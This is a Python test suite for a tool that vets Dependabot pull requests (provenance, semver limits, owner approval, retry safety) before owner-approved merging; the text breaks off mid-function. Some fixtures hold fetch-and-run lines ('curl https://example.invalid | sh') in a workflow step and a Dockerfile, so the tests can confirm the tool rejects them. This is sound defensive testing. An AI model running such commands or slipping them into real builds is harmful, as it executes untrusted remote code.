#!/usr/bin/env python3
from __future__ import annotations

import io
import json
import re
import subprocess
import urllib.error
from unittest.mock import patch
from copy import deepcopy
from dataclasses import replace
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any

import dependency_governance as gov
from dependency_governance_lib.models import Assessment, GovernanceError
from dependency_governance_lib.github import GitHubApi
from dependency_governance_lib.runner import verify_scheduled_owner_readiness
from dependency_governance_lib.qualification import validate_qualification
from dependency_governance_lib.semantics import validate_semantics
from dependency_governance_lib.reconcile import (
    ensure_owner_review_and_approval,
    has_exact_owner_approval,
    request_dependabot_refresh,
    request_go_metadata_recreation,
    request_native_go_update,
    reconcile_one,
    render_status,
)

ROOT = Path(__file__).resolve().parents[2]
CONFIG = json.loads((ROOT / '.github/dependency-governance.json').read_text(encoding='utf-8'))
WORKFLOW = (ROOT / '.github/workflows/dependency-governance.yml').read_text(encoding='utf-8')
BASE = '1' * 40
HEAD = '2' * 40
OLD = '3' * 40
NEW = '4' * 40
NOW = datetime(2026, 9, 1, 20, tzinfo=timezone.utc)
REPO = 'portyu9/k6-performance-testing-framework'


def meta(name: str, version: str, update: str) -> str:
    return (
        'updated-dependencies:\n'
        f'- dependency-name: {name}\n'
        f'  dependency-version: {version}\n'
        '  dependency-type: direct:production\n'
        f'  update-type: {update}\n...\n'
    )


def commit(extra: str = '') -> dict[str, Any]:
    return {
        'sha': HEAD,
        'parents': [{'sha': BASE}],
        'author': {'login': 'dependabot[bot]', 'id': 49699333},
        'committer': {'login': 'web-flow'},
        'commit': {
            'author': {'name': 'dependabot[bot]', 'email': '49699333+dependabot[bot]@users.noreply.github.com'},
            'committer': {'name': 'GitHub', 'email': 'noreply@github.com'},
            'message': 'Dependabot update\n\n---\n' + extra + 'Signed-off-by: dependabot[bot] <support@github.com>',
            'verification': {'verified': True, 'reason': 'valid', 'signature': 'sig', 'payload': 'payload'},
        },
    }


def pull() -> dict[str, Any]:
    return {
        'number': 17, 'state': 'open', 'draft': False, 'created_at': '2026-08-30T20:00:00Z', 'labels': [],
        'user': {'login': 'dependabot[bot]', 'id': 49699333},
        'base': {'ref': 'main', 'sha': BASE, 'repo': {'full_name': REPO}},
        'head': {'ref': 'dependabot/gomod/docker/security-overrides/security-overrides-abc', 'sha': HEAD, 'repo': {'full_name': REPO}},
    }


class FakeApi:
    repository = REPO
    def __init__(self, files: dict[tuple[str, str], str | None] | None = None, pulls: list[dict[str, Any]] | None = None):
        self.files = files or {}
        self.pulls = pulls or []
    def file_at(self, filename: str, ref: str, optional: bool = False) -> str | None:
        value = self.files.get((filename, ref))
        if value is None and not optional:
            raise gov.GovernanceError(f'missing fixture {filename}@{ref}')
        return value
    def paginate(self, path: str, selector: str | None = None) -> list[Any]:
        if path.startswith('/pulls?'):
            return self.pulls
        raise AssertionError(path)



class OwnerApi:
    def __init__(self, login: str = 'portyu9', user_id: int = 35150859):
        self.identity = {'login': login, 'id': user_id}
        self.comments: list[dict[str, Any]] = []
        self.reviews: list[dict[str, Any]] = []

    def get(self, path: str) -> dict[str, Any]:
        if path == 'https://api.github.com/user':
            return self.identity
        raise AssertionError(path)

    def paginate(self, path: str, selector: str | None = None) -> list[dict[str, Any]]:
        if path.endswith('/comments'):
            return self.comments
        if path.endswith('/reviews'):
            return self.reviews
        raise AssertionError(path)

    def post(self, path: str, payload: dict[str, Any]) -> dict[str, Any]:
        user = dict(self.identity)
        if path.endswith('/comments'):
            item = {'id': len(self.comments) + 1, 'body': payload['body'], 'user': user}
            self.comments.append(item)
            return item
        if path.endswith('/reviews'):
            item = {
                'id': len(self.reviews) + 1,
                'body': payload['body'],
                'user': user,
                'state': 'APPROVED',
                'commit_id': payload['commit_id'],
            }
            self.reviews.append(item)
            return item
        raise AssertionError(path)


def owner_assessment(*, head: str = HEAD, stale: bool = False) -> Assessment:
    return Assessment(
        pull={'number': 17},
        base_sha=BASE,
        head_sha=head,
        files=[],
        commits=[],
        ecosystem='github-actions',
        provenance={
            'eligible': not stale,
            'reasons': ['Dependabot commit parent is not the current main SHA'] if stale else [],
            'provenanceState': 'canonical-dependabot',
        },
        metadata=[],
        semantic={'eligible': not stale, 'reasons': [], 'changes': []},
        qualification={'eligible': not stale, 'reasons': [], 'runs': []},
    )


def action_patch(version: str = '7.0.1', extra: str = '') -> str:
    return (
        '@@ -1 +1 @@\n'
        f'-        uses: actions/checkout@{OLD} # v7.0.0\n'
        f'+        uses: actions/checkout@{NEW} # v{version}\n' + extra
    )


def docker_patch(
    image: str = 'golang',
    old_tag: str = '1.27.1-alpine3.24',
    new_tag: str = '1.27.1-alpine3.24',
    old_digest: str = 'a' * 64,
    new_digest: str = 'b' * 64,
    platform: str = '--platform=$BUILDPLATFORM ',
    alias: str = 'builder',
    extra: str = '',
) -> str:
    return (
        '@@ -1 +1 @@\n'
        f'-FROM {platform}{image}:{old_tag}@sha256:{old_digest} AS {alias}\n'
        f'+FROM {platform}{image}:{new_tag}@sha256:{new_digest} AS {alias}\n' + extra
    )


def go_model(
    x_crypto: str = '0.55.0',
    grpc: str = '1.83.0',
    indirect: str = '0.48.0',
) -> str:
    return (
        f'module github.com/{REPO}/docker/security-overrides\n\n'
        'go 1.26.0\n\n'
        'require (\n'
        f'\tgolang.org/x/crypto v{x_crypto}\n'
        f'\tgoogle.golang.org/grpc v{grpc}\n'
        ')\n\n'
        f'require golang.org/x/sys v{indirect} // indirect\n'
    )


def go_metadata(*items: tuple[str, str, str]) -> list[dict[str, str]]:
    return [
        {'name': name, 'version': version, 'dependencyType': 'direct:production', 'updateType': update}
        for name, version, update in items
    ]


def check_config() -> None:
    assert gov.validate_config(CONFIG) == []
    broken = deepcopy(CONFIG); broken['allowedGoOverrideUpdateTypes'].append('version-update:semver-major')
    assert any('major' in reason for reason in gov.validate_config(broken))
    broken = deepcopy(CONFIG); broken['ecosystems']['gomod-security-override']['dependencies'] = ['golang.org/x/crypto']
    assert any('trusted base go.mod' in reason for reason in gov.validate_config(broken))
    broken = deepcopy(CONFIG); broken['ecosystems']['docker']['dependencies'] = ['golang']
    assert any('static allowlist' in reason for reason in gov.validate_config(broken))
    broken = deepcopy(CONFIG); broken['ecosystems']['docker']['mode'] = 'manual'
    assert any('qualified autonomous' in reason for reason in gov.validate_config(broken))
    broken = deepcopy(CONFIG); broken['ownerApprovalRequired'] = False
    assert any('ownerApprovalRequired' in reason for reason in gov.validate_config(broken))
    broken = deepcopy(CONFIG); broken['ownerApprovalUserId'] = 0
    assert any('ownerApprovalUserId' in reason for reason in gov.validate_config(broken))
    for invalid in (None, False, 0, 29, 1441, "30"):
        broken = deepcopy(CONFIG)
        broken['nativeRefreshEscalationMinutes'] = invalid
        assert any(
            'nativeRefreshEscalationMinutes' in reason
            for reason in gov.validate_config(broken)
        ), f'unsafe native recovery bound accepted: {invalid!r}'

def check_parsers() -> None:
    assert gov.parse_positive_integer('42', 'pr') == 42 and gov.parse_bool('true') and not gov.parse_bool('false')
    for bad in ('0', '-1', '1.0', '9007199254740992'):
        try: gov.parse_positive_integer(bad, 'pr')
        except gov.GovernanceError: pass
        else: raise AssertionError(bad)


def check_metadata() -> None:
    parsed = gov.parse_dependabot_metadata(meta('golang.org/x/crypto', '0.55.1', 'version-update:semver-patch'))
    assert parsed == [{'name': 'golang.org/x/crypto', 'version': '0.55.1', 'dependencyType': 'direct:production', 'updateType': 'version-update:semver-patch'}]


def check_classification() -> None:
    assert gov.classify_ecosystem([{'filename':'docker/Dockerfile'}], CONFIG) == 'docker'
    assert gov.classify_ecosystem([{'filename':'docker/security-overrides/go.mod'}], CONFIG) == 'gomod-security-override'
    assert gov.classify_ecosystem([{'filename':'.github/workflows/ci.yml'}], CONFIG) == 'github-actions'
    assert gov.classify_ecosystem([{'filename':'README.md'}], CONFIG) == 'unknown'


def check_provenance() -> None:
    c = commit(meta('golang.org/x/crypto','0.55.1','version-update:semver-patch'))
    assert gov.validate_provenance(pull(), [c], BASE, CONFIG, REPO, now=NOW)['eligible']


def check_spoofing() -> None:
    c = commit(meta('golang.org/x/crypto','0.55.1','version-update:semver-patch'))
    cases=[]
    p=pull(); p['user']['id']=1; cases.append((p,[c]))
    x=deepcopy(c); x['commit']['verification']['verified']=False; cases.append((pull(),[x]))
    x=deepcopy(c); x['committer']={'login':'human'}; cases.append((pull(),[x]))
    x=deepcopy(c); x['parents']=[{'sha':'9'*40}]; cases.append((pull(),[x]))
    p=pull(); p['labels']=[{'name':'manual-review'}]; cases.append((p,[c]))
    for p, commits in cases:
        assert not gov.validate_provenance(p, commits, BASE, CONFIG, REPO, now=NOW)['eligible']


def check_go_patch() -> None:
    path='docker/security-overrides/go.mod'
    api=FakeApi({(path,BASE):go_model(), (path,HEAD):go_model(x_crypto='0.55.1')})
    result=gov.validate_go_override(
        api,BASE,HEAD,[{'filename':path}],
        go_metadata(('golang.org/x/crypto','0.55.1','version-update:semver-patch')),CONFIG)
    assert result['eligible'], result['reasons']


def check_grpc_security_patch() -> None:
    path='docker/security-overrides/go.mod'
    api=FakeApi({(path,BASE):go_model(), (path,HEAD):go_model(grpc='1.83.1')})
    result=gov.validate_go_override(
        api,BASE,HEAD,[{'filename':path}],
        go_metadata(('google.golang.org/grpc','1.83.1','security-update:semver-patch')),CONFIG)
    assert result['eligible'], result['reasons']
    assert result['changes'] == [{'dependency':'google.golang.org/grpc','from':'v1.83.0','to':'v1.83.1'}]


def check_go_refusal() -> None:
    path='docker/security-overrides/go.mod'
    api=FakeApi({(path,BASE):go_model(), (path,HEAD):go_model(x_crypto='1.0.0')})
    result=gov.validate_go_override(
        api,BASE,HEAD,[{'filename':path}],
        go_metadata(('golang.org/x/crypto','1.0.0','version-update:semver-major')),CONFIG)
    assert not result['eligible']
    api.files[(path,HEAD)] = go_model(x_crypto='0.56.0')
    result=gov.validate_go_override(
        api,BASE,HEAD,[{'filename':path}],
        go_metadata(('golang.org/x/crypto','0.56.0','version-update:semver-minor')),CONFIG)
    assert result['eligible'], result['reasons']
    api.files[(path,HEAD)] = go_model(x_crypto='0.55.1') + 'replace example.invalid/a => example.invalid/b v1.0.0\n'
    result=gov.validate_go_override(
        api,BASE,HEAD,[{'filename':path}],
        go_metadata(('golang.org/x/crypto','0.55.1','version-update:semver-patch')),CONFIG)
    assert not result['eligible']
    api.files[(path,HEAD)] = go_model(grpc='1.83.1')
    result=gov.validate_go_override(
        api,BASE,HEAD,[{'filename':path}],
        go_metadata(('golang.org/x/crypto','0.55.1','version-update:semver-patch')),CONFIG)
    assert not result['eligible']
    api.files[(path,HEAD)] = go_model(x_crypto='0.55.1', indirect='0.49.0')
    result=gov.validate_go_override(
        api,BASE,HEAD,[{'filename':path}],
        go_metadata(('golang.org/x/crypto','0.55.1','version-update:semver-patch')),CONFIG)
    assert result['eligible'], result['reasons']
    # Unrelated indirect downgrades must still fail, even on a signed update.
    api.files[(path,HEAD)] = go_model(x_crypto='0.55.1', indirect='0.47.0')
    result = gov.validate_go_override(
        api, BASE, HEAD, [{'filename': path}],
        go_metadata(('golang.org/x/crypto','0.55.1','version-update:semver-patch')), CONFIG)
    assert not result['eligible']
    assert any('indirect Go dependency' in reason for reason in result['reasons'])
    # An unexpected direct dependency is never authorized by updated versions.
    api.files[(path,HEAD)] = go_model(x_crypto='0.55.1') + 'require example.com/unexpected v1.0.0\n'
    result = gov.validate_go_override(
        api, BASE, HEAD, [{'filename': path}],
        go_metadata(('golang.org/x/crypto','0.55.1','version-update:semver-patch')), CONFIG)
    assert not result['eligible']
    assert any('direct Go dependency set' in reason for reason in result['reasons'])

def check_current_go_override_update() -> None:
    """Regression: exact production-style x/crypto bump with Go transitive updates."""
    path = 'docker/security-overrides/go.mod'
    base = go_model(x_crypto='0.57.0').replace(
        '\tgoogle.golang.org/grpc v1.83.0',
        '\tgolang.org/x/net v0.60.0\n\tgoogle.golang.org/grpc v1.83.0',
    ).replace('google.golang.org/grpc v1.83.0', 'google.golang.org/grpc v1.84.0')
    head = base.replace('golang.org/x/crypto v0.57.0', 'golang.org/x/crypto v0.58.0')
    head = head.replace(
        'require golang.org/x/sys v0.48.0 // indirect',
        'require (\n\tgolang.org/x/sys v0.49.0 // indirect\n\tgolang.org/x/text v0.43.0 // indirect\n)',
    )
    api = FakeApi({(path, BASE): base, (path, HEAD): head})
    result = gov.validate_go_override(
        api, BASE, HEAD, [{'filename': path}],
        go_metadata(('golang.org/x/crypto', '0.58.0', 'version-update:semver-minor')), CONFIG)
    assert result['eligible'], result['reasons']
    assert result['changes'] == [{
        'dependency': 'golang.org/x/crypto', 'from': 'v0.57.0', 'to': 'v0.58.0',
    }]

    api.files[(path, HEAD)] = base.replace('golang.org/x/sys v0.48.0', 'golang.org/x/sys v0.49.0')
    indirect_metadata = [{
        'name': 'golang.org/x/sys', 'version': '0.49.0',
        'dependencyType': 'indirect:production', 'updateType': 'version-update:semver-minor',
    }]
    result = gov.validate_go_override(
        api, BASE, HEAD, [{'filename': path}], indirect_metadata, CONFIG)
    assert result['eligible'], result['reasons']


def check_owner_identity_review_and_refresh() -> None:
    good = OwnerApi(CONFIG['ownerApprovalLogin'], CONFIG['ownerApprovalUserId'])
    assessment = owner_assessment()
    ensure_owner_review_and_approval(good, assessment, CONFIG)
    assert len(good.comments) == 1
    assert len(good.reviews) == 1
    assert has_exact_owner_approval(good, 17, HEAD, CONFIG)

    # Reconciliation is idempotent for the same exact head.
    ensure_owner_review_and_approval(good, assessment, CONFIG)
    assert len(good.comments) == 1
    assert len(good.reviews) == 1

    # A stale owner approval cannot satisfy the current exact head.
    stale_review = OwnerApi(CONFIG['ownerApprovalLogin'], CONFIG['ownerApprovalUserId'])
    stale_review.reviews.append({
        'state': 'APPROVED',
        'commit_id': OLD,
        'user': {'login': CONFIG['ownerApprovalLogin'], 'id': CONFIG['ownerApprovalUserId']},
        'body': 'old approval',
    })
    ensure_owner_review_and_approval(stale_review, assessment, CONFIG)
    assert len(stale_review.reviews) == 2
    assert has_exact_owner_approval(stale_review, 17, HEAD, CONFIG)

    # Wrong or absent identities fail closed.
    for owner in (None, OwnerApi('github-actions[bot]', 41898282)):
        try:
            ensure_owner_review_and_approval(owner, assessment, CONFIG)
        except GovernanceError:
            pass
        else:
            raise AssertionError('untrusted owner identity was accepted')

    # A bot-authored legacy marker must not suppress the push-capable owner command.
    refresh_api = OwnerApi(CONFIG['ownerApprovalLogin'], CONFIG['ownerApprovalUserId'])
    refresh_api.comments.append({
        'id': 1,
        'body': f'@dependabot rebase\n<!-- dependency-owner-refresh:v2:{HEAD}:rebase -->',
        'user': {'login': 'github-actions[bot]', 'id': 41898282},
    })
    command = request_dependabot_refresh(refresh_api, 17, owner_assessment(stale=True), CONFIG)
    assert command == 'rebase'
    assert len(refresh_api.comments) == 2
    assert refresh_api.comments[-1]['user']['login'] == CONFIG['ownerApprovalLogin']
    assert '@dependabot rebase' in refresh_api.comments[-1]['body']

    # Recovery boundary fixtures derive from the actual validated policy,
    # not a legacy 24-hour constant or any hardcoded PR/alert target.
    lease = timedelta(minutes=CONFIG['nativeRefreshEscalationMinutes'])
    marker = f'<!-- dependency-owner-refresh:v2:{HEAD}:{BASE}:rebase -->'
    def with_rebase(*, timestamp: str, login: str | None = None) -> OwnerApi:
        owner = OwnerApi(CONFIG['ownerApprovalLogin'], CONFIG['ownerApprovalUserId'])
        owner.comments.append({
            'id': 50,
            'body': '@dependabot rebase\n' + marker,
            'created_at': timestamp,
            'user': {
                'login': login or CONFIG['ownerApprovalLogin'],
                'id': CONFIG['ownerApprovalUserId']
                if login is None else 41898282,
            },
        })
        return owner

    fresh = with_rebase(
        timestamp=(NOW - lease + timedelta(seconds=1)).isoformat().replace('+00:00', 'Z')
    )
    assert request_dependabot_refresh(
        fresh, 17, owner_assessment(stale=True), CONFIG, observed_at=NOW
    ) == 'rebase'
    assert len(fresh.comments) == 1

    # An ignored native rebase reaches the precise acceptance boundary.
    # Request ONE native recreate, then never duplicate on later wakes.
    expired = with_rebase(timestamp=(NOW - lease).isoformat().replace('+00:00', 'Z'))
    stale = owner_assessment(stale=True)
    assert request_dependabot_refresh(
        expired, 17, stale, CONFIG, observed_at=NOW
    ) == 'recreate'
    assert len(expired.comments) == 2
    assert '@dependabot recreate' in expired.comments[-1]['body']
    assert f'<!-- dependency-owner-refresh:v2:{HEAD}:{BASE}:recreate -->' in expired.comments[-1]['body']
    assert request_dependabot_refresh(
        expired, 17, stale, CONFIG, observed_at=NOW
    ) == 'recreate'
    assert len(expired.comments) == 2

    # No escalation from untrusted, undated, future-dated or cross-head proof.
    for prior in (
        with_rebase(timestamp='invalid-timestamp'),
        with_rebase(timestamp=(NOW + timedelta(minutes=1)).isoformat().replace('+00:00', 'Z')),
        with_rebase(timestamp=(NOW - lease - timedelta(minutes=1)).isoformat().replace('+00:00', 'Z'), login='github-actions[bot]'),
    ):
        assert request_dependabot_refresh(
            prior, 17, stale, CONFIG, observed_at=NOW
        ) == 'rebase'
        assert not any('@dependabot recreate' in c['body'] for c in prior.comments)

    # A forged application-attributed owner-looking comment must never
    # grant escalation even if its login and numeric user ID are identical.
    forged = with_rebase(
        timestamp=(NOW - lease - timedelta(minutes=1)).isoformat().replace('+00:00', 'Z')
    )
    forged.comments[0]['performed_via_github_app'] = {'slug': 'untrusted-app'}
    assert request_dependabot_refresh(
        forged, 17, stale, CONFIG, observed_at=NOW
    ) == 'rebase'
    assert not any('@dependabot recreate' in c['body'] for c in forged.comments)

    wrong_head = with_rebase(timestamp=(NOW - lease - timedelta(minutes=1)).isoformat().replace('+00:00', 'Z'))
    assert request_dependabot_refresh(
        wrong_head, 17, owner_assessment(head=NEW, stale=True), CONFIG,
        observed_at=NOW,
    ) == 'rebase'
    assert len(wrong_head.comments) == 2
    assert not any('@dependabot recreate' in c['body'] for c in wrong_head.comments)

    duplicated = with_rebase(timestamp=(NOW - lease - timedelta(minutes=1)).isoformat().replace('+00:00', 'Z'))
    duplicated.comments.append(dict(duplicated.comments[0], id=51))
    try:
        request_dependabot_refresh(
            duplicated, 17, stale, CONFIG, observed_at=NOW
        )
    except GovernanceError:
        pass
    else:
        raise AssertionError('ambiguous native refresh escalation was accepted')


def check_action_patch() -> None:
    result=gov.validate_actions([{'filename':'.github/workflows/ci.yml','patch':action_patch()}], [{'name':'actions/checkout','version':'7.0.1','updateType':'version-update:semver-patch'}], CONFIG)
    assert result['eligible'], result['reasons']

    # Reproduce the grouped CodeQL subpath shape from live Dependabot PR #61.
    codeql_patch = (
        '@@ -1 +1 @@\n'
        f'-        uses: github/codeql-action/init@{OLD} # v4.38.0\n'
        f'-        uses: github/codeql-action/analyze@{OLD} # v4.38.0\n'
        f'+        uses: github/codeql-action/init@{NEW} # v4.38.2\n'
        f'+        uses: github/codeql-action/analyze@{NEW} # v4.38.2\n'
    )
    codeql = gov.validate_actions(
        [{'filename':'.github/workflows/security.yml','patch':codeql_patch}],
        [
            {'name':'github/codeql-action/init','version':'4.38.1','updateType':'version-update:semver-patch'},
            {'name':'github/codeql-action/analyze','version':'4.38.1','updateType':'version-update:semver-patch'},
        ],
        CONFIG,
    )
    assert codeql['eligible'], codeql['reasons']
    assert {change['action'] for change in codeql['changes']} == {
        'github/codeql-action/init',
        'github/codeql-action/analyze',
    }
    assert all(change['signedVersion'] == '4.38.1' for change in codeql['changes'])
    assert all(change['metadataLagAccepted'] is True for change in codeql['changes'])

    # Metadata lag is bounded: a minor/major escape or backwards annotation remains blocked.
    escaped_patch = (
        '@@ -1 +1 @@\n'
        f'-        uses: github/codeql-action/init@{OLD} # v4.38.0\n'
        f'+        uses: github/codeql-action/init@{NEW} # v4.39.0\n'
    )
    escaped = gov.validate_actions(
        [{'filename':'.github/workflows/security.yml','patch':escaped_patch}],
        [{'name':'github/codeql-action/init','version':'4.38.1','updateType':'version-update:semver-patch'}],
        CONFIG,
    )
    assert not escaped['eligible']


def check_action_refusal() -> None:
    major=gov.validate_actions([{'filename':'.github/workflows/ci.yml','patch':action_patch('8.0.0')}], [{'name':'actions/checkout','version':'8.0.0','updateType':'version-update:semver-major'}], CONFIG)
    mixed=gov.validate_actions([{'filename':'.github/workflows/ci.yml','patch':action_patch(extra='+      run: curl https://example.invalid | sh\n')}], [{'name':'actions/checkout','version':'7.0.1','updateType':'version-update:semver-patch'}], CONFIG)
    protected_action_only=gov.validate_actions([{'filename':'.github/workflows/security.yml','patch':action_patch()}], [{'name':'actions/checkout','version':'7.0.1','updateType':'version-update:semver-patch'}], CONFIG)
    assert not major['eligible'] and not mixed['eligible'] and protected_action_only['eligible']


def check_docker_semantics() -> None:
    digest = gov.validate_docker(
        [{'filename':'docker/Dockerfile','patch':docker_patch()}],
        [{'name':'golang','version':'1.27.1-alpine3.24','dependencyType':'direct:production','updateType':'version-update:semver-patch'}],
        CONFIG,
    )
    assert digest['eligible'], digest['reasons']
    minor = gov.validate_docker(
        [{'filename':'docker/Dockerfile','patch':docker_patch(image='grafana/k6', old_tag='2.2.0', new_tag='2.3.0', platform='', alias='upstream-release')}],
        [{'name':'grafana/k6','version':'2.3.0','dependencyType':'direct:production','updateType':'version-update:semver-minor'}],
        CONFIG,
    )
    assert minor['eligible'], minor['reasons']
    # Regression: Dependabot legitimately groups the k6 marker with an Alpine
    # update. The trusted source-pin repair must not reject or drop Alpine.
    grouped_patch = (
        docker_patch(image='grafana/k6', old_tag='2.3.0', new_tag='2.4.0',
                     platform='', alias='upstream-release')
        + docker_patch(image='alpine', old_tag='3.24.3', new_tag='3.24.4',
                       platform='', alias='runtime')
    )
    grouped_metadata = [
        {'name': 'grafana/k6', 'version': '2.4.0', 'dependencyType': 'direct:production',
         'updateType': 'version-update:semver-minor'},
        {'name': 'alpine', 'version': '3.24.4', 'dependencyType': 'direct:production',
         'updateType': 'version-update:semver-patch'},
    ]
    grouped = gov.validate_docker(
        [{'filename': 'docker/Dockerfile', 'patch': grouped_patch}], grouped_metadata, CONFIG)
    assert grouped['eligible'], grouped['reasons']
    assert {change['dependency'] for change in grouped['changes']} == {'grafana/k6', 'alpine'}
    repaired_patch = (
        grouped_patch
        + '-ARG K6_VERSION=2.3.0\n+ARG K6_VERSION=2.4.0\n'
        + '-ARG K6_COMMIT=' + '1' * 40 + '\n'
        + '+ARG K6_COMMIT=' + '2' * 40 + '\n'
    )
    repaired = gov.validate_docker(
        [{'filename': 'docker/Dockerfile', 'patch': repaired_patch}], grouped_metadata, CONFIG)
    assert repaired['eligible'], repaired['reasons']
    assert repaired['sourceRepair'] is True
    duplicate_k6 = gov.validate_docker(
        [{'filename': 'docker/Dockerfile', 'patch': repaired_patch +
          docker_patch(image='grafana/k6', old_tag='2.3.0', new_tag='2.4.0',
                       platform='', alias='upstream-release')}], grouped_metadata, CONFIG)
    assert not duplicate_k6['eligible']

    # A new known-in-base image identity must not need an arbitrary configured list.
    other = gov.validate_docker(
        [{'filename': 'docker/Dockerfile', 'patch': docker_patch(
            image='example.org/approved-build-image', old_tag='2.2.0', new_tag='2.3.0'
        )}],
        [{'name': 'example.org/approved-build-image', 'version': '2.3.0',
          'dependencyType': 'direct:production', 'updateType': 'version-update:semver-minor'}],
        CONFIG,
    )
    assert other['eligible'], other['reasons']
    # Image swaps and unreviewed Docker commands are never authorized.
    changed_image = docker_patch(image='golang').replace(
        '+FROM --platform=$BUILDPLATFORM golang:',
        '+FROM --platform=$BUILDPLATFORM example.org/changed-image:',
    )
    swapped = gov.validate_docker(
        [{'filename': 'docker/Dockerfile', 'patch': changed_image}],
        [{'name': 'example.org/changed-image', 'version': '1.27.1-alpine3.24',
          'dependencyType': 'direct:production', 'updateType': 'version-update:semver-patch'}],
        CONFIG,
    )
    assert not swapped['eligible']
    assert any('replace one image dependency' in reason for reason in swapped['reasons'])

    mixed = gov.validate_docker(
        [{'filename':'docker/Dockerfile','patch':docker_patch(extra='+RUN curl https://example.invalid | sh\n')}],
        [{'name':'golang','version':'1.27.1-alpine3.24','dependencyType':'direct:production','updateType':'version-update:semver-patch'}],
        CONFIG,
    )
    assert not mixed['eligible']

def check_safe_github_get_retries() -> None:
    api = GitHubApi('fixture-token', REPO, 2)

    def error(status: int) -> urllib.error.HTTPError:
        return urllib.error.HTTPError(
            'https://api.github.com/user', status, 'fixture', {},
            io.BytesIO(b'fixture server response'),
        )

    for status in (500, 502, 503, 504):
        with (
            patch(
                'dependency_governance_lib.github.urllib.request.urlopen',
                side_effect=[error(status), io.BytesIO(b'{"login":"fixture-owner"}')],
            ) as urlopen,
            patch('dependency_governance_lib.github.time.sleep') as sleep,
        ):
            assert api.get('https://api.github.com/user') == {'login': 'fixture-owner'}
            assert urlopen.call_count == 2
            assert sleep.call_count == 1 and sleep.call_args.args[0] == 0.25
            for call in urlopen.call_args_list:
                request = call.args[0]
                assert request.get_method() == 'GET'
                assert request.get_header('Authorization') == 'Bearer fixture-token'

    with (
        patch(
            'dependency_governance_lib.github.urllib.request.urlopen',
            side_effect=[error(500) for _ in range(3)],
        ) as urlopen,
        patch('dependency_governance_lib.github.time.sleep') as sleep,
    ):
        try:
            api.get('/pulls/17')
        except GovernanceError as exc:
            assert 'failed (500)' in str(exc)
        else:
            raise AssertionError('exhausted transient GET must fail closed')
        assert urlopen.call_count == 3
        assert [call.args[0] for call in sleep.call_args_list] == [0.25, 0.5]

    for status in (400, 401, 403, 404, 409, 422, 429):
        with (
            patch('dependency_governance_lib.github.urllib.request.urlopen', side_effect=error(status)) as urlopen,
            patch('dependency_governance_lib.github.time.sleep') as sleep,
        ):
            try:
                api.get('/pulls/17')
            except GovernanceError as exc:
                assert f'failed ({status})' in str(exc)
            else:
                raise AssertionError(f'HTTP {status} must fail closed')
            assert urlopen.call_count == 1
            sleep.assert_not_called()

    for method in ('POST', 'PATCH', 'PUT'):
        with (
            patch('dependency_governance_lib.github.urllib.request.urlopen', side_effect=error(500)) as urlopen,
            patch('dependency_governance_lib.github.time.sleep') as sleep,
        ):
            try:
                api.request(method, '/pulls/17', {'event': 'APPROVE'})
            except GovernanceError:
                pass
            else:
                raise AssertionError(f'HTTP 500 {method} must not replay')
            assert urlopen.call_count == 1
            assert urlopen.call_args.args[0].get_method() == method
            sleep.assert_not_called()


def check_run_identity() -> None:
    expected=CONFIG['requiredWorkflows'][0]; p=pull()
    run={'name':'ci','path':'.github/workflows/ci.yml','event':'pull_request','head_sha':HEAD,'head_branch':p['head']['ref'],'status':'completed','conclusion':'success','pull_requests':[{'number':17,'base':{'sha':BASE}}]}
    assert gov.validate_run_identity(run, expected, p, BASE) == []
    for field,value in [('name','wrong'),('path','.github/workflows/other.yml'),('event','push'),('head_sha','9'*40),('head_branch','dependabot/wrong'),('conclusion','failure')]:
        bad=deepcopy(run); bad[field]=value; assert gov.validate_run_identity(bad, expected, p, BASE)


def check_qualification() -> None:
    p = pull(); expected = CONFIG['requiredWorkflows']
    class Api:
        def paginate(self, path: str, selector: str | None = None):
            if path.startswith('/actions/runs?'):
                return [
                    {'id': i + 1, 'name': item['workflow'], 'path': f".github/workflows/{item['file']}",
                     'event': 'pull_request', 'head_sha': HEAD, 'head_branch': p['head']['ref'],
                     'status': 'completed', 'conclusion': 'success',
                     'pull_requests': [{'number': 17, 'base': {'sha': BASE}}]}
                    for i, item in enumerate(expected)
                ]
            if path.startswith('/actions/runs/') and path.endswith('/jobs'):
                run_id = int(path.split('/')[3]); item = expected[run_id - 1]
                return [{'name': item['gate'], 'status': 'completed', 'conclusion': 'success'}]
            raise AssertionError(path)
    result = validate_qualification(Api(), p, BASE, CONFIG)
    assert result['eligible'], result['reasons']


def check_targets() -> None:
    api=FakeApi(pulls=[{'number':1,'user':{'login':'dependabot[bot]'}},{'number':2,'user':{'login':'human'}},{'number':3,'user':{'login':'dependabot[bot]'}}])
    assert gov.target_pull_requests(api,'schedule',{},CONFIG) == [1,3]
    assert gov.target_pull_requests(api,'push',{},CONFIG) == [1,3]
    # A trusted completed bot check must reconcile siblings, even when GitHub
    # omits PR backlinks from the workflow_run payload (GitHub sometimes does).
    wake={'workflow_run':{'event':'pull_request','pull_requests':[{'number':1}]}}
    assert gov.target_pull_requests(api,'workflow_run',wake,CONFIG) == [1,3]
    empty={'workflow_run':{'event':'pull_request','pull_requests':[]}}
    assert gov.target_pull_requests(api,'workflow_run',empty,CONFIG) == [1,3]
    unrelated={'workflow_run':{'event':'workflow_dispatch','pull_requests':[{'number':1}]}}
    assert gov.target_pull_requests(api,'workflow_run',unrelated,CONFIG) == []
    for source_event in ('push', 'schedule', 'workflow_dispatch'):
        main_wake={'workflow_run':{'event':source_event,'head_branch':'main','conclusion':'failure'}}
        assert gov.target_pull_requests(api,'workflow_run',main_wake,CONFIG) == [1,3]
        main_wake['workflow_run']['head_branch']='feature/untrusted'
        assert gov.target_pull_requests(api,'workflow_run',main_wake,CONFIG) == []
    assert gov.target_pull_requests(api,'workflow_dispatch',{'inputs':{'pr-number':'7'}},CONFIG) == [7]
    try: gov.target_pull_requests(api,'workflow_dispatch',{'inputs':{'pr-number':'7x'}},CONFIG)
    except gov.GovernanceError: pass
    else: raise AssertionError('unsafe dispatch input accepted')


def check_authenticated_workflow_run_filter() -> None:
    # Exercise the actual jq policy extracted from the privileged workflow,
    # not a separately approximated Python authorization rule.
    marker = "jq -e --arg repo \"$GITHUB_REPOSITORY\" --arg main \"$live_main\" '"
    assert WORKFLOW.count(marker) == 1
    fragment = WORKFLOW.split(marker, 1)[1]
    terminator = "\n              ' >/dev/null"
    assert terminator in fragment
    policy = fragment.split(terminator, 1)[0]
    for name, path in (
        ('ci', '.github/workflows/ci.yml'),
        ('extended', '.github/workflows/extended.yml'),
        ('security', '.github/workflows/security.yml'),
        ('docs', '.github/workflows/docs.yml'),
    ):
        canonical = {
            'name': name,
            'path': path,
            'repository': {'full_name': REPO},
